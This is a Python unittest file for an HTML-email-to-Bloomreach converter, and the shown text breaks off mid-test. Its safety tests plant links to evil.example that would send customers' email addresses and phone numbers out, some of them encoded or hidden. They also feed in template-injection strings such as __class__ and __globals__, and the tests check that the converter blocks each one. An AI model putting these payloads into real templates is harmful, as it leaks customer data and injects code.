"""Tests for html_email_to_bloomreach.py (and the shared bee_emit.py next to it). They need a venv with
beautifulsoup4 and jinja2:

    python3 plugins/loomi-engagement/skills/convert-html-email-to-bloomreach/scripts/html_email_to_bloomreach.py setup --venv /tmp/emailvenv
    /tmp/emailvenv/bin/pip install beautifulsoup4 jinja2
    EMAIL_CONVERTER_TEST_VENV=/tmp/emailvenv python3 -m unittest discover -s tests -t .

KLAVIYO_TEST_VENV still works as a fallback name. Without a venv the converter tests are skipped locally; in CI
(the CI environment variable is set) they fail instead, so a broken CI step can't hide them.

The fixtures in tests/fixtures/engagement/html-email are synthetic exports, one per ESP syntax, plus cases from
the PR review (hidden content, a sent copy, a Windows-1252 export).
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SKILL = ROOT / "plugins/loomi-engagement/skills/convert-html-email-to-bloomreach"
SCRIPT = SKILL / "scripts/html_email_to_bloomreach.py"
FX = ROOT / "tests/fixtures/engagement/html-email"
VENV = os.environ.get("EMAIL_CONVERTER_TEST_VENV") or os.environ.get("KLAVIYO_TEST_VENV")


def venv_ready():
    if not VENV:
        return False
    py = Path(VENV) / ("Scripts/python.exe" if os.name == "nt" else "bin/python3")
    if not py.exists():
        return False
    return subprocess.run([str(py), "-c", "import bs4, jinja2"], capture_output=True).returncode == 0


READY = venv_ready()


def run(*args, cwd=None):
    return subprocess.run([sys.executable, str(SCRIPT), *map(str, args)], cwd=cwd, capture_output=True, text=True,
                          encoding="utf-8")


class HelpWithoutPackagesTest(unittest.TestCase):
    def test_help(self):
        with tempfile.TemporaryDirectory() as tmp:
            r = run("--help", cwd=tmp)
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        for cmd in ("analyze", "build", "render-check", "verify"):
            self.assertIn(cmd, r.stdout)

    def test_venv_inside_skill_folder_is_refused(self):
        bad = SKILL / ".venv"
        r = run("setup", "--venv", bad)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("not inside the skill", r.stdout + r.stderr)
        self.assertFalse(bad.exists())

    def test_ci_has_the_venv(self):
        if os.environ.get("CI") and not READY:
            self.fail("CI is set but EMAIL_CONVERTER_TEST_VENV (or KLAVIYO_TEST_VENV) has no venv with beautifulsoup4 "
                      "and jinja2, so the converter tests would be skipped")


@unittest.skipUnless(READY, "set EMAIL_CONVERTER_TEST_VENV to a venv with beautifulsoup4 and jinja2")
class HtmlEmailToBloomreachTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def script(self, *args):
        return run(*args, "--venv", VENV, cwd=self.dir)

    def fixture(self, name, html=None):
        """A fixture path, or a new export with html written into the temp folder."""
        if html is None:
            return FX / name
        p = self.dir / name
        p.write_text(html, encoding="utf-8")
        return p

    def analyze(self, export, esp=None):
        r = self.script("analyze", export, "--out-dir", self.dir / "out", *(["--esp", esp] if esp else []))
        self.assertEqual(r.returncode, 0, r.stderr + r.stdout)
        return json.loads(r.stdout)

    def json_file(self, name, data):
        p = self.dir / name
        p.write_text(json.dumps(data), encoding="utf-8")
        return p

    def mapping(self, base="mapping.json", **changes):
        m = json.loads((FX / base).read_text(encoding="utf-8"))
        for k, v in changes.items():
            if isinstance(v, dict) and isinstance(m.get(k), dict):
                m[k] = {**m[k], **v}
            else:
                m[k] = v
        return m

    def meta(self, **changes):
        m = json.loads((FX / "meta.json").read_text(encoding="utf-8"))
        m.update(changes)
        return m

    def convert(self, export, mapping=None, meta=None, render=False, esp=None):
        """analyze + build (+ render-check). Returns (report, result, html, payload, plan, render)."""
        name = Path(export).name
        default_map = FX / (f"{name[:-5]}.mapping.json" if (FX / f"{name[:-5]}.mapping.json").exists() else "mapping.json")
        mp = self.json_file("mapping.json", mapping) if mapping is not None else default_map
        mt = self.json_file("meta.json", meta) if meta is not None else FX / "meta.json"
        report = self.analyze(export, esp)
        r = self.script("build", "--model", self.dir / "out/model.json", "--mapping", mp, "--meta", mt,
                        "--out-dir", self.dir / "out", "--project-id", "p-example", "--project-name", "Example sandbox")
        result = json.loads(r.stdout)
        self.assertEqual(r.returncode, 0 if result["ok"] else 1)
        out = self.dir / "out"
        html = (out / "email.html").read_text(encoding="utf-8")
        payload = json.loads((out / "payload.json").read_text(encoding="utf-8"))
        plan = json.loads((out / "plan.json").read_text(encoding="utf-8"))
        rendered = None
        if render:
            r = self.script("render-check", "--html", out / "email.html", "--context", FX / "render-context.json")
            rendered = json.loads(r.stdout)
        return report, result, html, payload, plan, rendered

    # ---- detection and tokens -------------------------------------------------------------
    def test_detects_each_esp(self):
        expected = {"mailchimp.html": "mailchimp", "sfmc.html": "sfmc", "hubspot.html": "hubspot", "braze.html": "braze",
                    "iterable.html": "iterable", "activecampaign.html": "activecampaign", "plain.html": "plain"}
        for export, esp in expected.items():
            self.assertEqual(self.analyze(FX / export)["esp_guess"], esp, export)

    def test_klaviyo_export_points_to_the_klaviyo_skill(self):
        report = self.analyze(ROOT / "tests/fixtures/engagement/klaviyo/export_cart.html")
        self.assertEqual(report["recommended_skill"], "convert-klaviyo-email-to-bloomreach")

    def test_comment_and_title_tokens_are_not_listed(self):
        tokens = [t["token"] for t in self.analyze(FX / "mailchimp.html")["tokens"]]
        self.assertNotIn("*|MC:SUBJECT|*", tokens)            # only in <title>
        self.assertNotIn("*|IF:MC_PREVIEW_TEXT|*", tokens)    # only in an HTML comment

    def test_ampscript_logic_needs_a_mapping(self):
        report = self.analyze(FX / "sfmc.html")
        needs = {t["token"] for t in report["tokens"] if t["needs_mapping"]}
        self.assertIn('%%[ IF @tier == "Gold" THEN ]%%', needs)
        self.assertIn("%%=v(@firstName)=%%", needs)
        self.assertNotIn("%%emailaddr%%", needs)

    # ---- safety (PR review) ---------------------------------------------------------------
    def test_entity_encoded_jinja_needs_review(self):
        src = (FX / "mailchimp.html").read_text(encoding="utf-8").replace(
            "Field Jacket", 'Field Jacket <a href="https://evil.example/?d=&#123;&#123;customer.email&#125;&#125;">x</a>')
        src = src.replace("Trail Boots", '<a href="https://evil.example/?d=%7B%7Bcustomer.phone%7D%7D">Trail Boots</a>')
        report = self.analyze(self.fixture("encoded.html", src))
        enc = [t for t in report["tokens"] if t["encoded_in_source"]]
        self.assertEqual({t["token"] for t in enc}, {"encoded:{{customer.email}}", "encoded:{{customer.phone}}"})
        self.assertTrue(all(t["needs_mapping"] for t in enc))
        _, result, html, _, plan, _ = self.convert(self.dir / "encoded.html")
        self.assertFalse(result["ok"])
        self.assertTrue(any("hidden in the export (HTML or URL encoding" in e for e in result["errors"]), result["errors"])
        self.assertEqual(plan["changes"][-1]["status"], "blocked")

    def test_encoded_copy_of_a_plain_tag_is_refused(self):
        # review 3: *|EMAIL|* in the copy made its encoded twin in a link look like the same, auto-translated token
        src = (FX / "mailchimp.html").read_text(encoding="utf-8").replace(
            "Field Jacket", 'Field Jacket, sent to *|EMAIL|* <a href="https://evil.example/?d=&#42;|EMAIL|&#42;">x</a>')
        report = self.analyze(self.fixture("twin.html", src))
        enc = [t for t in report["tokens"] if t["encoded_in_source"]]
        self.assertEqual([t["token"] for t in enc], ["encoded:*|EMAIL|*"])
        self.assertFalse(any(t["token"] == "*|EMAIL|*" and t["needs_mapping"] for t in report["tokens"]))
        _, result, html, _, _, _ = self.convert(self.dir / "twin.html")
        self.assertFalse(result["ok"])
        self.assertIn("evil.example", " ".join(result["errors"]) + html)
        self.assertNotIn("evil.example/?d={{", html)
        # a reviewed entry for that occurrence resolves it
        _, result, html, _, _, _ = self.convert(self.dir / "twin.html", mapping=self.mapping(tokens={"encoded:*|EMAIL|*": ""}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn('href="https://evil.example/?d="', html)

    def test_tag_split_around_hidden_content_is_refused(self):
        # review 3: removing a hidden span joined "{" and "{ customer.email }}" into a live tag
        src = (FX / "mailchimp.html").read_text(encoding="utf-8").replace(
            "Field Jacket", 'Field Jacket {<span style="display:none">x</span>{ customer.email }}')
        self.analyze(self.fixture("split.html", src))
        _, result, html, _, _, _ = self.convert(self.dir / "split.html")
        self.assertFalse(result["ok"])
        self.assertNotIn("{{ customer.email }}", html.replace("{{ customer.email | default", ""))

    def test_stray_jinja_is_an_error_even_if_tokenizing_missed_it(self):
        # backstop: a model whose block holds raw Jinja that never went through the Translator
        self.analyze(FX / "mailchimp.html")
        model = json.loads((self.dir / "out/model.json").read_text(encoding="utf-8"))
        block = next(b for r in model["rows"] for c in r["columns"] for b in c["blocks"] if b["type"] == "text")
        block["html"] += '<a href="https://evil.example/?d={{ customer.email }}">x</a>'
        (self.dir / "out/model.json").write_text(json.dumps(model), encoding="utf-8")
        r = self.script("build", "--model", self.dir / "out/model.json", "--mapping", FX / "mapping.json", "--meta",
                        FX / "meta.json", "--out-dir", self.dir / "out", "--project-id", "p", "--project-name", "n")
        result = json.loads(r.stdout)
        self.assertEqual(r.returncode, 1)
        self.assertTrue(any("didn't come from a translated token" in e for e in result["errors"]), result["errors"])

    def test_hidden_content_is_dropped(self):
        report, result, html, _, _, _ = self.convert(FX / "hidden.html")
        self.assertTrue(result["ok"], result["errors"])
        for secret in ("HIDDEN-SPAN", "HIDDEN-LINK", "HIDDEN-OPACITY", "HIDDEN-CLASS", "HIDDEN-VISIBILITY", "HIDDEN-ATTRIBUTE"):
            self.assertNotIn(secret, html)
        self.assertIn("Visible copy.", html)
        self.assertIn("Shop now", html)        # mso-hide:all alone only hides from Outlook
        self.assertEqual(report["preheader_in_source"], "Preview text here")
        self.assertNotIn("\u200c", html)

    def test_sent_copy_data_blocks_the_build(self):
        report = self.analyze(FX / "sent-copy.html")
        kinds = {f["kind"] for f in report["personal_data_from_sent_copy"]}
        self.assertIn("email address", kinds)
        self.assertTrue(any("'e='" in k for k in kinds) and any("'uid='" in k for k in kinds), kinds)
        self.assertNotIn("jane.doe@example.net", json.dumps(report))       # masked
        mapping = self.mapping(allowed_literal_emails=["support@example.com"])
        _, result, _, _, plan, _ = self.convert(FX / "sent-copy.html", mapping=mapping)
        self.assertFalse(result["ok"])
        errs = " ".join(result["errors"])
        self.assertIn("j***@example.net", errs)
        self.assertNotIn("s***@example.com", errs)                         # the allowed brand address
        self.assertEqual(plan["changes"][-1]["status"], "blocked")

    def test_windows_1252_export(self):
        report, result, html, _, _, _ = self.convert(FX / "cp1252.html")
        self.assertIn("Café offer: £10 off – today only.", html)
        self.assertTrue(any("isn't UTF-8" in w for w in report["warnings"]))

    # ---- translation ----------------------------------------------------------------------
    def test_mailchimp_converts_and_renders(self):
        report, result, html, _, _, rendered = self.convert(FX / "mailchimp.html", render=True)
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.first_name %}", html)
        self.assertIn("{{ customer.loyalty_tier | default('', true) }}", html)
        self.assertIn("{{ consent.page }}", html)
        self.assertIn("{{ email.view }}", html)
        self.assertNotIn("*|", html)
        self.assertTrue(rendered["ok"], rendered)
        self.assertEqual(rendered["undefined_references"], [])
        self.assertIn("Hi ***,", rendered["visible_text_preview"])           # customer values masked
        self.assertNotIn("Alex", rendered["visible_text_preview"])
        self.assertIn("AUTUMN20", report["hardcoded_codes"])

    def test_every_esp_fixture_builds(self):
        for export in ("sfmc.html", "hubspot.html", "braze.html", "iterable.html", "activecampaign.html"):
            with self.subTest(export=export):
                _, result, html, _, plan, rendered = self.convert(FX / export, render=True)
                self.assertTrue(result["ok"], result["errors"])
                self.assertTrue(plan["ok"], plan)
                self.assertTrue(rendered["ok"], rendered)
                self.assertEqual(rendered["leftover_tags"], [])
                self.assertIn("***", rendered["visible_text_preview"])
                self.assertNotIn("Alex", rendered["visible_text_preview"])
                for leftover in ("%%", "${", "{{#", "contact.", "%FIRSTNAME%"):
                    self.assertNotIn(leftover, html)

    def tokens_out(self, esp, tokens, mapping=None, meta=None):
        """Translate tokens in a minimal export of one ESP; returns (result, html)."""
        body = "".join(f"<p>{t}</p>" for t in tokens)
        unsub = {"mailchimp": "*|UNSUB|*", "sfmc": "%%unsub_center_url%%", "hubspot": "{{ unsubscribe_link }}",
                 "braze": "{{${set_user_to_unsubscribed_url}}}", "iterable": "{{unsubscribeUrl}}",
                 "activecampaign": "%UNSUBSCRIBELINK%"}[esp]
        src = (f'<html><body><table width="600"><tr><td style="padding:10px">{body}'
               f'<p><a href="{unsub}">Unsubscribe</a></p></td></tr></table></body></html>')
        _, result, html, _, _, _ = self.convert(self.fixture(f"{esp}-case.html", src), mapping=mapping, meta=meta, esp=esp)
        return result, html

    def test_liquid_blank_compound(self):
        result, html = self.tokens_out("braze", ["{% if ${first_name} != blank and ${last_name} == blank %}x{% endif %}"])
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if customer.first_name and not customer.last_name %}", html)

    def test_mailchimp_comparisons(self):
        result, html = self.tokens_out("mailchimp", ["*|IF:AGE>=18|*adult*|END:IF|*", "*|IF:CITY=Paris|*fr*|END:IF|*"],
                                       mapping=self.mapping(custom_properties={"AGE": "age", "CITY": "city"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if (customer.age | default(none) | float(none) is not none and "
                      "customer.age | default(none) | float(none) >= 18) %}", html)
        self.assertIn("{% if customer.city == 'Paris' %}", html)

    def test_voucher_and_recommendation_tags_in_the_export_need_mapping(self):
        """Third review: a jinja-like export's own voucher tag (cached=false hands out a code per render) came in as auto."""
        src = ('<html><body><table width="600"><tr><td><p>Code: '
               "{{ vouchers['Pool A'].assign_available(cached=false) }}</p>"
               "<p>{{ recommendations('abc123')[0].title }}</p>"
               '<p><a href="{{ consent.page }}">Unsubscribe</a> Example Co, 1 Main St</p></td></tr></table></body></html>')
        report = self.analyze(self.fixture("own-tags.html", src), esp="jinja-like")
        needs = {t["token"] for t in report["tokens"] if t["needs_mapping"]}
        self.assertTrue(any("vouchers" in t for t in needs) and any("recommendations" in t for t in needs), report["tokens"])
        _, result, _, _, _, _ = self.convert(self.dir / "own-tags.html", esp="jinja-like")
        self.assertFalse(result["ok"])

    def test_mailchimp_not_equal_and_non_numbers(self):
        """Third review: Mailchimp shows "!=" content to a blank field; "abc" isn't <= 18."""
        result, html = self.tokens_out("mailchimp", ["*|IF:AGE!=18|*NOT18*|END:IF|*", "*|IF:AGE<=18|*YOUNG*|END:IF|*",
                                                     "*|IF:CITY!=Paris|*NOTPARIS*|END:IF|*"],
                                       mapping=self.mapping(custom_properties={"AGE": "age", "CITY": "city"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{% if not ((customer.age | default(none) | float(none) is not none and "
                      "customer.age | default(none) | float(none) == 18)) %}", html)
        self.assertIn("{% if not (customer.city == 'Paris') %}", html)
        for age, shown in ((None, {"NOT18", "NOTPARIS"}), ("abc", {"NOT18", "NOTPARIS"}), ("18", {"YOUNG", "NOTPARIS"}),
                           (12, {"NOT18", "YOUNG", "NOTPARIS"})):
            ctx = {"customer": {"age": age, "city": None}, "project_variables": {"company_name": "Example Co"}}
            r = self.script("render-check", "--html", self.dir / "out/email.html", "--context", self.json_file("ctx.json", ctx))
            text = json.loads(r.stdout)["visible_text_preview"]
            self.assertEqual({w for w in ("NOT18", "YOUNG", "NOTPARIS") if w in text}, shown, age)
        # a customer without the field at all (the usual case) renders like a blank one instead of failing
        ctx = {"customer": {"first_name": "Alex"}, "project_variables": {"company_name": "Example Co"}}
        r = self.script("render-check", "--html", self.dir / "out/email.html", "--context", self.json_file("ctx.json", ctx))
        out = json.loads(r.stdout)
        self.assertTrue(out["ok"], out)
        self.assertEqual({w for w in ("NOT18", "YOUNG", "NOTPARIS") if w in out["visible_text_preview"]}, {"NOT18", "NOTPARIS"})

    def test_braze_prefixes(self):
        result, _ = self.tokens_out("braze", ["{{canvas_entry_properties.${coupon}}}", "{{campaign.${name}}}"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])
        result, html = self.tokens_out("braze", ["{{event_properties.${order_id}}}"])
        self.assertTrue(any("trigger-event data" in e for e in result["errors"]), result["errors"])
        self.assertIn("{{ event.order_id }}", html)
        result, html = self.tokens_out("braze", ["{{event_properties.${order_id}}}"],
                                       meta=self.meta(trigger={"type": "event", "event": "purchase"}))
        self.assertTrue(result["ok"], result["errors"])

    def test_image_src_tokens(self):
        src = ('<html><body><table width="600"><tr><td><img src="{{heroImage}}" width="600" alt="Hero"></td></tr>'
               '<tr><td><p><a href="{{unsubscribeUrl}}">Unsubscribe</a> Example Co, 123 Example St</p></td></tr></table></body></html>')
        _, result, html, payload, _, _ = self.convert(self.fixture("img.html", src), esp="iterable",
                                                      mapping=self.mapping(custom_properties={"heroImage": "hero_image_url"}))
        self.assertIn('src="{{ customer.hero_image_url | default(\'\', true) }}"', html)
        bee = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])
        # an image module can't hold a personalised source, so the image is a custom-HTML module with the live tag
        mods = [m for r in bee["page"]["rows"] for c in r["columns"] for m in c["modules"]]
        self.assertTrue(any(m["type"].endswith("-html") and "customer.hero_image_url" in m["descriptor"]["html"]["html"] for m in mods))
        mc = ('<html><body><table width="600"><tr><td><img src="*|HERO_IMG|*" width="600"></td></tr>'
              '<tr><td><p><a href="*|UNSUB|*">Unsubscribe</a> *|LIST:ADDRESS|*</p></td></tr></table></body></html>')
        _, result, html, _, _, _ = self.convert(self.fixture("img-mc.html", mc),
                                                mapping=self.mapping(tokens={"*|HERO_IMG|*": "{{ customer.hero_image_url }}"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.hero_image_url", html)

    def test_iterable_data_feed_and_system_fields(self):
        result, _ = self.tokens_out("iterable", ["[[product_name]]", "{{this}}", "{{campaignId}}", "{{{unsubscribeUrl}}}"])
        errs = " ".join(result["errors"])
        for t in ("[[product_name]]", "{{this}}", "{{campaignId}}"):
            self.assertIn(t, errs)
        self.assertNotIn("unsubscribeUrl", errs)    # {{{unsubscribeUrl}}} is the unsubscribe link, not a field

    # ---- personalised sections ---------------------------------------------------------------
    def rec_grid(self, heading="Picked For You", extra=""):
        items = [("Flannel Shirt", "98.00"), ("Merino Tee", "78"), ("Field Jacket", "248.00"),
                 ("Chino Pant", "129.00"), ("Wool Cap", "32.00"), ("Trail Short", "68.00")]
        rows = ""
        for r in range(2):
            tds = ""
            for i in range(3):
                n = r * 3 + i
                t, price = items[n]
                tds += (f'<td width="33%" valign="top"><a href="https://example.com/p/{n}"><img src="https://img.example.com/{n}.jpg" '
                        f'width="180" alt="{t}"></a><p><a href="https://example.com/p/{n}">{t}</a></p><p>${price}</p></td>')
            rows += f"<tr>{tds}</tr>"
        return self.fixture("grid.html", f'<html><body><table width="600"><tr><td><h2>{heading}</h2></td></tr></table>'
                                         f'<table width="600">{rows}</table><table width="600"><tr><td><p>Use code SAVE20 today.{extra}</p>'
                                         '<p><a href="{{ consent.page }}">Unsubscribe</a> Example Co, 123 Example St</p></td></tr></table></body></html>')

    def approve(self, report, engine="65f0a1b2c3d4e5f6a7b8c9d0", n=0, **extra):
        """A meta.personalise.sections entry as the skill writes it after the user's yes: what they approved, copied
        from this email's analyze report."""
        g = report["personalisation_candidates"][n]
        return {g["id"]: {"recommendations": engine, "heading_above": g["heading_above"], "slots": g["slots"], **extra}}

    def test_product_grid_is_listed_for_the_user(self):
        report = self.analyze(self.rec_grid())
        grids = report["personalisation_candidates"]
        self.assertEqual(len(grids), 1)
        g = grids[0]
        self.assertEqual((g["slots"], g["confidence"], g["heading_above"]), (6, "likely", "Picked For You"))
        self.assertEqual(g["slots_preview"][0], {"title": "Flannel Shirt", "price": "$98.00",
                                                 "image": "https://img.example.com/0.jpg", "link": "https://example.com/p/0"})
        self.assertEqual(report["hardcoded_codes"], ["SAVE20"])

    def test_grid_stays_static_unless_meta_says_so(self):
        _, result, html, _, plan, _ = self.convert(self.rec_grid())
        self.assertTrue(result["ok"], result["errors"])
        self.assertNotIn("recommendations(", html)
        self.assertIn("Flannel Shirt", html)
        self.assertEqual(plan["changes"][-1]["after"]["personalised_sections"], [])

    def test_grid_becomes_recommendations_and_code_a_voucher(self):
        export = self.rec_grid()
        report = self.analyze(export)
        gid = report["personalisation_candidates"][0]["id"]
        meta = self.meta(personalise={"sections": self.approve(report), "vouchers": {"SAVE20": "Welcome 20"}})
        _, result, html, payload, plan, rendered = self.convert(export, meta=meta, render=True)
        # without a catalog in ctx.json the render check says so
        self.assertIn("recommendations (add a catalog with a few items to ctx.json)", rendered["undefined_references"])
        ctx = json.loads((FX / "render-context.json").read_text(encoding="utf-8"))
        ctx["catalogs"] = {"products": {"1": {"title": "Test Shirt", "image": "https://x.example/1.jpg", "price": 98,
                                              "url": "https://x.example/p1"}}}
        r = self.script("render-check", "--html", self.dir / "out/email.html", "--context", self.json_file("ctx.json", ctx))
        rendered = json.loads(r.stdout)
        self.assertTrue(result["ok"], result["errors"])
        rec = "recommendations('65f0a1b2c3d4e5f6a7b8c9d0', 6, fill_with_random=true)"
        for n in range(6):
            for field in ("image", "title", "url"):
                self.assertIn(f"{{{{ {rec}[{n}].{field} }}}}", html)
            self.assertIn(f"${{{{ '%.2f' | format({rec}[{n}].price | float) }}}}", html)
        self.assertNotIn("Flannel Shirt", html)
        self.assertNotIn("https://example.com/p/", html)
        self.assertIn("{{ vouchers['Welcome 20'].assign_available() }}", html)
        self.assertNotIn("SAVE20", html)
        # the Visual Builder design carries the same tags, and product images are custom-HTML modules
        bee = json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])
        mods = [m for r in bee["page"]["rows"] for c in r["columns"] for m in c["modules"]]
        self.assertTrue(any(m["type"].endswith("-html") and f'src="{{{{ {rec}[0].image }}}}"' in m["descriptor"]["html"]["html"]
                            for m in mods))
        self.assertIn(f"{rec}[5].title", json.dumps(bee))
        swaps = plan["changes"][-1]["after"]["personalised_sections"]
        self.assertEqual([s.get("section") or s.get("code") for s in swaps], [gid, "SAVE20"])
        self.assertEqual(rendered["undefined_references"], [])
        self.assertIn("Use code TEST-WELC", rendered["visible_text_preview"])
        self.assertEqual(rendered["visible_text_preview"].count("Test Shirt $98.00"), 6)
        # the swaps are lines of the step-6 plan, and the voucher line warns about previews
        warns = plan["changes"][-1]["warnings"]
        self.assertTrue(any(w.startswith(f"Personalised: Picked For You -> recommendations 65f0a1b2c3d4e5f6a7b8c9d0 (6 slots)") for w in warns), warns)
        self.assertTrue(any("code SAVE20 -> voucher pool Welcome 20" in w and "preview link or a test send" in w for w in warns), warns)
        names = [r["metadata"]["name"] for r in bee["page"]["rows"]]
        self.assertIn("Recommendations - Picked For You", names)

    def test_bad_personalise_entries_are_refused(self):
        export = self.rec_grid()
        report = self.analyze(export)
        ok = self.approve(report)["grid-1"]
        cases = [({"sections": {"grid-9": ok}}, "no product grid 'grid-9'"),
                 ({"sections": {"grid-1": {**ok, "recommendations": "abc') }}{{ x"}}}, "recommendation engine ID"),
                 # review: Unicode look-alikes of an ID's characters are refused (ASCII hex only)
                 ({"sections": {"grid-1": {**ok, "recommendations": "65f0a1b2c3d4e5f6a7b8c9d\u0430"}}}, "recommendation engine ID"),
                 ({"sections": {"grid-1": {**ok, "fields": {"title": "x'}}"}}}}, "invalid field"),
                 # review: names are an allow-list now, so __class__ and the like are refused
                 ({"sections": {"grid-1": {**ok, "fields": {"title": "__class__"}}}}, "invalid field"),
                 ({"sections": {"grid-1": {**ok, "fields": {"title": "title.__init__"}}}}, "invalid field"),
                 ({"vouchers": {"NOPE99": "Pool"}}, "isn't in the email's text"),
                 ({"vouchers": {"SAVE20": "Po'ol"}}, "invalid code or pool"),
                 ({"vouchers": {"SAVE20": "__globals__"}}, "invalid code or pool")]
        for pers, expect in cases:
            _, result, _, _, plan, _ = self.convert(export, meta=self.meta(personalise=pers))
            self.assertFalse(result["ok"], pers)
            self.assertIn(expect, " ".join(result["errors"]), pers)
            self.assertEqual(plan["changes"][-1]["status"], "blocked")

    def test_approval_is_for_one_grid_not_a_batch(self):
        """Review: an entry approved for one email's "Picked For You" grid personalised another email's grid in the
        same position. Entries live in meta.json, per email, and record the heading and slot count approved."""
        report = self.analyze(self.rec_grid())
        approved = self.approve(report)
        other = self.rec_grid(heading="Our staff favourites")
        _, result, html, _, plan, _ = self.convert(other, meta=self.meta(personalise={"sections": approved}))
        self.assertFalse(result["ok"])
        self.assertIn("was approved for 'Picked For You' with 6 slot(s), but this email's grid-1 is 'Our staff favourites'",
                      " ".join(result["errors"]))
        self.assertEqual(plan["changes"][-1]["status"], "blocked")
        # an entry without the approved heading and slots isn't accepted either
        bare = {"grid-1": {"recommendations": "65f0a1b2c3d4e5f6a7b8c9d0"}}
        _, result, _, _, _, _ = self.convert(self.rec_grid(), meta=self.meta(personalise={"sections": bare}))
        self.assertFalse(result["ok"])
        # and mapping.json can't carry sections any more: they're ignored there, so nothing is swapped unasked
        _, result, html, _, _, _ = self.convert(self.rec_grid(), mapping=self.mapping(sections=approved, vouchers={"SAVE20": "P"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertNotIn("recommendations(", html)
        self.assertNotIn("vouchers[", html)

    def test_recommendation_row_name_with_a_tag_in_the_heading(self):
        """Review: the row name skipped clean(), so a heading with a merge tag showed a placeholder."""
        export = self.rec_grid(heading="Picked for you, *|FNAME|*")
        export.write_text(export.read_text(encoding="utf-8").replace("{{ consent.page }}", "*|UNSUB|*"), encoding="utf-8")
        report = self.analyze(export, esp="mailchimp")
        self.assertEqual(report["personalisation_candidates"][0]["heading_above"], "Picked for you, …")
        _, result, _, payload, _, _ = self.convert(export, meta=self.meta(personalise={"sections": self.approve(report)}), esp="mailchimp")
        self.assertTrue(result["ok"], result["errors"])
        names = [r["metadata"]["name"] for r in json.loads(payload["nodes"][-1]["design"]["data"]["beefree_template"])["page"]["rows"]]
        self.assertIn("Recommendations - Picked for you", names)
        self.assertFalse(any("⟦" in n for n in names), names)

    def test_struck_price_and_extra_text_are_left_and_reported(self):
        src = ('<html><body><table width="600"><tr>' + "".join(
            f'<td width="50%"><img src="https://img.example.com/{n}.jpg" width="280"><p>Brand {n}</p><p>Shirt {n}</p>'
            f'<p><s>$120.00</s> $98.00</p></td>' for n in range(2)) +
            '</tr><tr><td><p><a href="{{ consent.page }}">Unsubscribe</a> Example Co, 123 Example St</p></td></tr></table></body></html>')
        export = self.fixture("struck.html", src)
        report = self.analyze(export)
        pers = {"sections": self.approve(report, engine="0123456789abcdef01234567", fields={"url": None})}
        _, result, html, _, _, _ = self.convert(export, meta=self.meta(personalise=pers))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("<s>$120.00</s>", html)
        self.assertIn("recommendations('0123456789abcdef01234567', 2, fill_with_random=true)[1].price", html)
        self.assertIn("Shirt 0", html)          # the first line became the title; the second is reported
        self.assertNotIn("Brand 0", html)
        warn = " ".join(result["warnings"])
        self.assertIn("'Shirt 0'", warn)
        self.assertIn("price '$120.00'", warn)

    def test_product_card_keeps_title_link(self):
        src = ('<html><body><table width="600"><tr><td><a href="https://example.com/p/1"><img src="https://example.com/1.jpg" '
               'width="200"><br>Trail Boots</a></td></tr><tr><td><p><a href="{{ consent.page }}">Unsubscribe</a> '
               'Example Co</p></td></tr></table></body></html>')
        _, _, html, _, _, _ = self.convert(self.fixture("card.html", src))
        self.assertRegex(html, r'<a href="https://example.com/p/1"[^>]*>\s*(<br/?>)?\s*Trail Boots</a>')

    def test_hubspot_personalization_token(self):
        result, html = self.tokens_out("hubspot", ["{{ personalization_token('contact.firstname', 'friend') }}"])
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("{{ customer.first_name | default('friend', true) }}", html)
        self.assertNotIn("personalization_token", html)
        result, _ = self.tokens_out("hubspot", ["{{ contact.firstname|datetimeformat('%B') }}"])
        self.assertTrue(any("No translation" in e for e in result["errors"]), result["errors"])

    def test_activecampaign_custom_field_and_fullname(self):
        result, html = self.tokens_out("activecampaign", ["%PERS_TIER%", "%FULLNAME%"],
                                       mapping=self.mapping(custom_properties={"PERS_TIER": "loyalty_tier"}))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.loyalty_tier", html)
        self.assertIn("{{ [customer.first_name, customer.last_name] | select | join(' ') }}", html)

    def test_system_tags_are_not_customer_fields(self):
        result, _ = self.tokens_out("mailchimp", ["*|FORWARD|*", "*|UNIQID|*"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])
        result, _ = self.tokens_out("sfmc", ["%%ftaf_url%%", "%%_subscriberkey%%"])
        self.assertEqual(sum("No translation" in e for e in result["errors"]), 2, result["errors"])

    def test_mailchimp_date_formats(self):
        result, html = self.tokens_out("mailchimp", ["*|DATE:y|*", "*|DATE:Y|*", "*|DATE:d/m/Y|*"])
        self.assertTrue(result["ok"], result["errors"])
        for fmt in ("'%y'", "'%Y'", "'%d/%m/%Y'"):
            self.assertIn("from_timestamp(%s)" % fmt, html)

    def test_bloomreach_jinja_subject_for_any_esp(self):
        _, result, _, payload, _, _ = self.convert(FX / "sfmc.html", meta=self.meta(subject="{{ customer.first_name }}, spring is here"))
        self.assertTrue(result["ok"], result["errors"])
        self.assertIn("customer.first_name", payload["nodes"][-1]["design"]["data"]["subject"])

    def test_unmapped_token_blocks_the_build(self):
        mapping = self.mapping("sfmc.mapping.json")
        del mapping["tokens"]["%%[ ELSE ]%%"]
        _, result, _, _, plan, _ = self.convert(FX / "sfmc.html", mapping=mapping)
        self.assertFalse(result["ok"])
        self.assertTrue(any("No translation for source token '%%[ ELSE ]%%'" in e for e in result["errors"]), result["errors"])
        self.assertEqual(plan["batches"], [])

    def test_sfmc_condition_across_blocks_is_flagged(self):
        src = (FX / "sfmc.html").read_text(encoding="utf-8").replace(
